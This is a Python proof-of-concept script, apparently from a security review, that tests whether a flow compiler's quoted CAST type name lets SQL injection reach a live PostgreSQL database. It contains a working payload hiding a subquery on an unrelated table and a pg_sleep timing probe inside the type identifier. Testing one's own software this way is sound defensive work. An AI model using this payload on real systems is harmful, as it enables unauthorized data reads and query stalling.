"""Verify end to end: does a quoted CAST/EXTRACT operand become executable SQL on the
live PostgreSQL? Compile a flow whose counts condition hides a subquery inside a quoted
cast type, then run the compiled 'counted' query through the real gateway and time it."""
import asyncio, copy, time, yaml
from truejoin.adapters.outbound.flows.flow_files import read_flow
from truejoin.adapters.outbound.sqlglot_flow import SqlglotFlowCompiler
from truejoin.bootstrap import load_settings
from truejoin.bootstrap import build_container

BASE = yaml.safe_load(open("/home/claude/truejoin/tests/flows/fixtures/tedarik/flows/supply-chain.yaml"))

# Hide a correlated subquery that reads res_partner (a table the flow does NOT read) and a
# pg_sleep inside the *type name* of a CAST, which the allow list treats as one identifier.
PAYLOAD_TYPE = "int) > (SELECT CASE WHEN (SELECT COUNT(*) FROM res_partner) > 0 THEN (SELECT 1 FROM pg_sleep(3)) ELSE 0 END) OR 1=(1"
EXPR = f'CAST(id AS "{PAYLOAD_TYPE}")'

async def main():
    raw = copy.deepcopy(BASE)
    raw["objects"]["order"]["counts"] = [{"expr": EXPR, "evidence": "human"}]
    flow = read_flow(yaml.safe_dump(raw))
    q = SqlglotFlowCompiler().compile(flow).query("counted")
    print("=== compiled SQL (counted) ===")
    print(q.sql[:800])
    settings = load_settings("/tmp/security-a1/config.yaml")
    container = build_container(settings)
    gw = container.gateways.create(settings.database("tedarik"))
    await gw.connect()
    try:
        values = q.bind({"at": __import__("datetime").datetime(2027,1,1)})
        t0 = time.time()
        rows = await gw.execute_query(q.sql, values)
        dt = time.time() - t0
        print(f"=== RAN on live PG in {dt:.2f}s, rows={list(rows)[:2]} ===")
    except Exception as e:
        print(f"=== gateway error {type(e).__name__}: {str(e)[:300]} ===")
    finally:
        await gw.disconnect()

asyncio.run(main())
